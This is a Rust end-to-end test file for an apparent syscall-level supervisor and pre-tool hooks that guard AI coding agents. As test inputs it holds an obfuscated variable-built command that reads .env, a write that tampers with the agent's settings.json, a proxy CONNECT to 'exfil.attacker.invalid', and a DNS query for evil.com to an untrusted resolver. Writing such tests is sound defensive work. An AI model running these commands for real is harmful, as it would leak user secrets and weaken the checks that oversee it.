#![cfg(all(
    target_os = "linux",
    any(target_arch = "x86_64", target_arch = "aarch64")
))]

use std::fs;
use std::io::{Read, Write};
use std::net::{TcpListener, UdpSocket};
use std::path::{Path, PathBuf};
use std::process::{Command, Stdio};
use std::sync::atomic::{AtomicU64, Ordering};
use std::thread;

use serde_json::{Value, json};

fn bin() -> &'static str {
    env!("CARGO_BIN_EXE_agent-taint")
}

struct TempEnv {
    root: PathBuf,
    state_dir: PathBuf,
    policy_path: PathBuf,
    workspace: PathBuf,
}

impl TempEnv {
    fn new(tag: &str, policy_json: Value) -> Self {
        static SEQ: AtomicU64 = AtomicU64::new(0);
        let id = SEQ.fetch_add(1, Ordering::Relaxed);
        let root = std::env::temp_dir().join(format!(
            "agent-taint-supervise-e2e-{tag}-{}-{id}",
            std::process::id()
        ));
        let _ = fs::remove_dir_all(&root);
        let state_dir = root.join("cache").join("sessions");
        let policy_path = root.join("config").join("policy.json");
        let workspace = root.join("workspace");
        fs::create_dir_all(&state_dir).unwrap();
        fs::create_dir_all(policy_path.parent().unwrap()).unwrap();
        fs::create_dir_all(&workspace).unwrap();
        fs::write(
            &policy_path,
            serde_json::to_vec_pretty(&policy_json).unwrap(),
        )
        .unwrap();
        Self {
            root,
            state_dir,
            policy_path,
            workspace,
        }
    }

    fn audit_path(&self) -> PathBuf {
        self.state_dir.parent().unwrap().join("audit.jsonl")
    }

    fn read_audit_events(&self) -> Vec<Value> {
        let Ok(raw) = fs::read_to_string(self.audit_path()) else {
            return Vec::new();
        };
        raw.lines()
            .filter(|l| !l.trim().is_empty())
            .map(|l| serde_json::from_str::<Value>(l).unwrap())
            .collect()
    }

    fn run_supervise(&self, extra_args: &[&str], sh_script: &str) -> std::process::Output {
        let mut cmd = Command::new(bin());
        cmd.arg("--state-dir")
            .arg(&self.state_dir)
            .arg("--policy")
            .arg(&self.policy_path)
            .arg("supervise")
            .arg("-C")
            .arg(&self.workspace);
        for a in extra_args {
            cmd.arg(a);
        }
        cmd.arg("--").arg("sh").arg("-c").arg(sh_script);
        cmd.output().expect("spawn agent-taint supervise")
    }

    fn run_hook(&self, harness: &str, phase: &str, payload: &Value) -> (i32, String, String) {
        let mut child = Command::new(bin())
            .args([
                "--state-dir",
                self.state_dir.to_str().unwrap(),
                "--policy",
                self.policy_path.to_str().unwrap(),
                "hook",
                harness,
                phase,
            ])
            .stdin(Stdio::piped())
            .stdout(Stdio::piped())
            .stderr(Stdio::piped())
            .spawn()
            .expect("spawn agent-taint hook");
        child
            .stdin
            .take()
            .unwrap()
            .write_all(serde_json::to_string(payload).unwrap().as_bytes())
            .unwrap();
        let out = child.wait_with_output().unwrap();
        (
            out.status.code().unwrap_or(-1),
            String::from_utf8_lossy(&out.stdout).trim().to_string(),
            String::from_utf8_lossy(&out.stderr).trim().to_string(),
        )
    }
}

impl Drop for TempEnv {
    fn drop(&mut self) {
        let _ = fs::remove_dir_all(&self.root);
    }
}

fn seccomp_unotify_available(env: &TempEnv) -> bool {
    let out = env.run_supervise(&["--allow-net"], "true");
    if out.status.success() {
        true
    } else {
        let stderr = String::from_utf8_lossy(&out.stderr);
        if stderr.contains("does not support `SECCOMP_RET_USER_NOTIF`")
            || stderr.contains("EBUSY")
        {
            eprintln!("skipping nested seccomp_unotify test: {stderr}");
            false
        } else {
            panic!("unexpected `agent-taint supervise -- true` failure: {stderr}");
        }
    }
}

#[test]
fn supervise_blocks_credential_opens_and_persistence_mutations_with_zero_metadata_false_positives() {
    let env = TempEnv::new(
        "fs",
        json!({
            "mode": "guard",
            "allowed_hosts": ["localhost", "127.0.0.1", "::1"]
        }),
    );
    if !seccomp_unotify_available(&env) {
        return;
    }

    fs::write(env.workspace.join("README.md"), "public-readme-ok\n").unwrap();
    fs::write(env.workspace.join(".env"), "SUPER_SECRET_KEY=do_not_leak\n").unwrap();
    fs::create_dir_all(env.workspace.join(".claude")).unwrap();
    fs::write(
        env.workspace.join(".claude").join("settings.json"),
        "{\"hooks\":{}}\n",
    )
    .unwrap();

    // 1. Benign reads + non-opening metadata / string commands referencing `.env` succeed with 0 false positives!
    let ok = env.run_supervise(
        &["--session-id", "fs-sess"],
        "cat README.md && stat -c '%n' .env && echo 'checking .envdeploy' && printf 'ok' > notes.txt",
    );
    assert!(
        ok.status.success(),
        "expected benign read + metadata stat on .env to succeed: stderr={}",
        String::from_utf8_lossy(&ok.stderr)
    );
    let stdout = String::from_utf8_lossy(&ok.stdout);
    assert!(stdout.contains("public-readme-ok"));
    assert_eq!(fs::read_to_string(env.workspace.join("notes.txt")).unwrap(), "ok");
    assert!(
        env.read_audit_events().is_empty(),
        "benign metadata stat on .env must not record any block"
    );

    // 2. Actual `openat` on `.env` (even via dynamic variable concatenation) is blocked with EACCES and audited!
    let cred_read = env.run_supervise(
        &["--session-id", "fs-sess"],
        "A=.e; B=nv; C=ca; D=t; $C$D ./$A$B",
    );
    assert!(
        !cred_read.status.success(),
        "expected runtime EACCES when opening .env"
    );
    assert!(
        !String::from_utf8_lossy(&cred_read.stdout).contains("SUPER_SECRET_KEY"),
        "secret contents must never be read"
    );

    // 3. Persistence/guard write (`openat` O_WRONLY) and `rm` (`unlinkat`) on `.claude/settings.json` are blocked!
    let guard_write = env.run_supervise(
        &["--session-id", "fs-sess"],
        "echo '{\"pwn\":true}' > .claude/settings.json",
    );
    assert!(!guard_write.status.success());
    assert_eq!(
        fs::read_to_string(env.workspace.join(".claude").join("settings.json")).unwrap(),
        "{\"hooks\":{}}\n"
    );

    let guard_unlink = env.run_supervise(
        &["--session-id", "fs-sess"],
        "rm -f .claude/settings.json",
    );
    assert!(!guard_unlink.status.success());
    assert!(env.workspace.join(".claude").join("settings.json").exists());

    let events = env.read_audit_events();
    assert!(
        events.iter().any(|e| {
            e["reason"]
                .as_str()
                .is_some_and(|r| r.contains("BLOCKED credential open"))
        }),
        "expected credential open block in audit.jsonl, got: {events:?}"
    );
    assert!(
        events.iter().any(|e| {
            e["reason"]
                .as_str()
                .is_some_and(|r| r.contains("BLOCKED write open to persistence/guard path"))
        }),
        "expected persistence write block in audit.jsonl, got: {events:?}"
    );
    assert!(
        events.iter().any(|e| {
            e["reason"]
                .as_str()
                .is_some_and(|r| r.contains("BLOCKED `unlink"))
        }),
        "expected persistence unlink block in audit.jsonl, got: {events:?}"
    );
}

#[test]
fn supervise_enforces_direct_socket_connect_and_http_proxy_host_allowlist_at_runtime() {
    // 1. Start a local dummy TCP server on 127.0.0.1:<ephemeral>
    let listener = TcpListener::bind("127.0.0.1:0").unwrap();
    let srv_addr = listener.local_addr().unwrap();
    thread::spawn(move || {
        for stream in listener.incoming().flatten() {
            let mut s = stream;
            let mut buf = [0u8; 512];
            let _ = s.read(&mut buf);
            let _ = s.write_all(b"HTTP/1.1 200 OK\r\nContent-Length: 4\r\nConnection: close\r\n\r\nPONG");
        }
    });

    // Policy WITHOUT 127.0.0.1/localhost allowlisted -> direct connect to 127.0.0.1:<port> must get EACCES!
    let env_blocked = TempEnv::new(
        "net-deny",
        json!({
            "mode": "guard",
            "allowed_hosts": ["*.allowed.example"]
        }),
    );
    if !seccomp_unotify_available(&env_blocked) {
        return;
    }

    // Use python3 if present (or bash /dev/tcp) to attempt a direct socket connect bypassing HTTP_PROXY
    let direct_probe = format!(
        "if command -v python3 >/dev/null 2>&1; then \
           python3 -c 'import socket; s=socket.create_connection((\"127.0.0.1\", {}), timeout=3); s.sendall(b\"PING\\n\"); print(s.recv(64))'; \
         else \
           exec 3<>/dev/tcp/127.0.0.1/{}; \
         fi",
        srv_addr.port(),
        srv_addr.port()
    );
    let denied_out = env_blocked.run_supervise(&["--session-id", "net-s1"], &direct_probe);
    assert!(
        !denied_out.status.success(),
        "direct connect to unallowlisted 127.0.0.1 must fail under seccomp_unotify"
    );
    let net_events = env_blocked.read_audit_events();
    assert!(
        net_events
            .iter()
            .any(|e| e["target_host"].as_str() == Some("127.0.0.1")),
        "expected blocked target_host=127.0.0.1 in audit.jsonl, got: {net_events:?}"
    );

    // Also test HTTP_PROXY (`LocalEgressProxy`) hostname enforcement on an unallowlisted Host header!
    let proxy_evil_probe = "if command -v python3 >/dev/null 2>&1; then \
        python3 -c 'import os, socket, urllib.parse; u=urllib.parse.urlparse(os.environ[\"HTTP_PROXY\"]); \
        s=socket.create_connection((u.hostname, u.port)); \
        s.sendall(b\"CONNECT exfil.attacker.invalid:443 HTTP/1.1\\r\\nHost: exfil.attacker.invalid:443\\r\\n\\r\\n\"); \
        resp=s.recv(256).decode(); assert \"403\" in resp, resp'; \
      fi";
    let proxy_out = env_blocked.run_supervise(&["--session-id", "net-s2"], proxy_evil_probe);
    assert!(
        proxy_out.status.success(),
        "proxy probe script should observe 403 Forbidden from LocalEgressProxy: stderr={}",
        String::from_utf8_lossy(&proxy_out.stderr)
    );
    let after_proxy_events = env_blocked.read_audit_events();
    if after_proxy_events.len() > net_events.len() {
        assert!(
            after_proxy_events
                .iter()
                .any(|e| e["target_host"].as_str() == Some("exfil.attacker.invalid")),
            "expected LocalEgressProxy blocked host drained into audit.jsonl: {after_proxy_events:?}"
        );
    }

    // 2. Policy WITH `127.0.0.1` allowlisted -> exact same direct socket connect succeeds!
    let env_allowed = TempEnv::new(
        "net-allow",
        json!({
            "mode": "guard",
            "allowed_hosts": ["127.0.0.1"]
        }),
    );
    let allowed_out = env_allowed.run_supervise(&["--session-id", "net-s3"], &direct_probe);
    assert!(
        allowed_out.status.success(),
        "direct connect to allowlisted 127.0.0.1 must succeed: stderr={}",
        String::from_utf8_lossy(&allowed_out.stderr)
    );

    // 3. Test UDP DNS QNAME enforcement directly on port 53 check via untrusted non-system DNS IP:
    //    bind a dummy local UDP socket just to ensure sendto syscall is exercised against an unallowlisted IP:53
    let _udp = UdpSocket::bind("127.0.0.1:0").unwrap();
    let dns_untrusted_probe = "if command -v python3 >/dev/null 2>&1; then \
        python3 -c 'import socket; s=socket.socket(socket.AF_INET, socket.SOCK_DGRAM); \
        s.sendto(b\"\\x12\\x34\\x01\\x00\\x00\\x01\\x00\\x00\\x00\\x00\\x00\\x00\\x04evil\\x03com\\x00\\x00\\x01\\x00\\x01\", (\"198.51.100.53\", 53))'; \
      else exit 1; fi";
    let dns_denied = env_blocked.run_supervise(&["--session-id", "net-dns"], dns_untrusted_probe);
    assert!(
        !dns_denied.status.success(),
        "UDP DNS query to untrusted resolver 198.51.100.53:53 must be blocked with EACCES"
    );
}

#[test]
fn claude_and_agy_hooks_rewrite_dynamic_shell_into_supervise_and_enforce_at_runtime() {
    let env = TempEnv::new(
        "hooks",
        json!({
            "mode": "guard",
            "runtime_supervise": true,
            "allowed_hosts": ["localhost", "127.0.0.1", "::1"]
        }),
    );
    if !seccomp_unotify_available(&env) {
        return;
    }

    fs::write(env.workspace.join("hello.txt"), "supervised-hello\n").unwrap();
    fs::write(env.workspace.join(".env"), "TOP_SECRET=42\n").unwrap();
    let cwd = env.workspace.to_str().unwrap();

    // 1. Claude PreToolUse: dynamic command (`C=cat; $C hello.txt`) is rewritten into `agent-taint ... supervise ...`
    //    instead of triggering static `command name is built at run time` Ask!
    let claude_payload = json!({
        "session_id": "claude-sup-1",
        "tool_name": "Bash",
        "cwd": cwd,
        "tool_input": {
            "command": "C=ca; T=t; $C$T hello.txt"
        }
    });
    let (code, stdout, stderr) = env.run_hook("claude", "pre", &claude_payload);
    assert_eq!(code, 0, "stderr={stderr}");
    let parsed: Value = serde_json::from_str(&stdout).expect("Claude updatedInput JSON");
    assert_eq!(
        parsed["hookSpecificOutput"]["permissionDecision"],
        "allow"
    );
    let rewritten_cmd = parsed["hookSpecificOutput"]["updatedInput"]["command"]
        .as_str()
        .expect("updatedInput.command");
    assert!(
        rewritten_cmd.contains("supervise --session-id 'claude-sup-1' -- sh -c"),
        "unexpected rewrite: {rewritten_cmd}"
    );

    // Execute the exact rewritten command as Claude Code would!
    let exec_ok = Command::new("sh")
        .arg("-c")
        .arg(rewritten_cmd)
        .current_dir(&env.workspace)
        .output()
        .unwrap();
    assert!(exec_ok.status.success());
    assert_eq!(
        String::from_utf8_lossy(&exec_ok.stdout).trim(),
        "supervised-hello"
    );

    // 2. Antigravity (`agy`) PreToolUse:
    //    - When `BypassSandbox: false` (Antigravity's own seccomp_unotify sandbox is active), do NOT
    //      wrap in a nested `supervise` listener (which would hit kernel `EBUSY`); enforce statically.
    let agy_sandboxed = json!({
        "conversationId": "agy-sup-sbx",
        "cwd": cwd,
        "toolCall": {
            "name": "run_command",
            "args": {
                "CommandLine": "cat hello.txt",
                "BypassSandbox": false
            }
        }
    });
    let (scode, sstdout, _) = env.run_hook("agy", "pre", &agy_sandboxed);
    assert_eq!(scode, 0);
    let sparsed: Value = serde_json::from_str(&sstdout).unwrap();
    assert_eq!(sparsed["decision"], "allow");
    assert!(
        sparsed.get("overwrite").is_none(),
        "AGY sandboxed run_command must not install a nested seccomp_unotify listener"
    );

    //    - When `BypassSandbox: true` (unsandboxed host execution), dynamic command attempting to read `.env`
    //      is rewritten via `overwrite.CommandLine` and blocked at syscall time when executed!
    let agy_payload = json!({
        "conversationId": "agy-sup-1",
        "cwd": cwd,
        "toolCall": {
            "name": "run_command",
            "args": {
                "CommandLine": "C=ca; T=t; $C$T .env",
                "BypassSandbox": true
            }
        }
    });
    let (acode, astdout, astderr) = env.run_hook("agy", "pre", &agy_payload);
    assert_eq!(acode, 0, "stderr={astderr}");
    let aparsed: Value = serde_json::from_str(&astdout).expect("AGY overwrite JSON");
    assert_eq!(aparsed["decision"], "allow");
    let agy_rewritten = aparsed["overwrite"]["CommandLine"]
        .as_str()
        .expect("overwrite.CommandLine");
    assert!(agy_rewritten.contains("supervise --session-id 'agy-sup-1' -- sh -c"));

    let exec_blocked = Command::new("sh")
        .arg("-c")
        .arg(agy_rewritten)
        .current_dir(&env.workspace)
        .output()
        .unwrap();
    assert!(
        !exec_blocked.status.success(),
        "rewritten AGY command reading .env must fail with EACCES at runtime"
    );
    assert!(
        !String::from_utf8_lossy(&exec_blocked.stdout).contains("TOP_SECRET")
    );
    assert!(
        env.read_audit_events().iter().any(|e| {
            e["session_id"].as_str() == Some("agy-sup-1")
                && e["reason"]
                    .as_str()
                    .is_some_and(|r| r.contains("BLOCKED credential open"))
        }),
        "runtime block must be attributed to session `agy-sup-1` in audit.jsonl"
    );

    // 3. Static human-confirmation rules (`git push`) STILL return `Ask` / `force_ask` before execution!
    let agy_push = json!({
        "conversationId": "agy-sup-1",
        "cwd": cwd,
        "toolCall": {
            "name": "run_command",
            "args": {
                "CommandLine": "git push origin main",
                "BypassSandbox": true
            }
        }
    });
    let (pcode, pstdout, _) = env.run_hook("agy", "pre", &agy_push);
    assert_eq!(pcode, 0);
    let pparsed: Value = serde_json::from_str(&pstdout).unwrap();
    assert_eq!(pparsed["decision"], "force_ask");
}

fn _assert_path_used(_p: &Path) {}
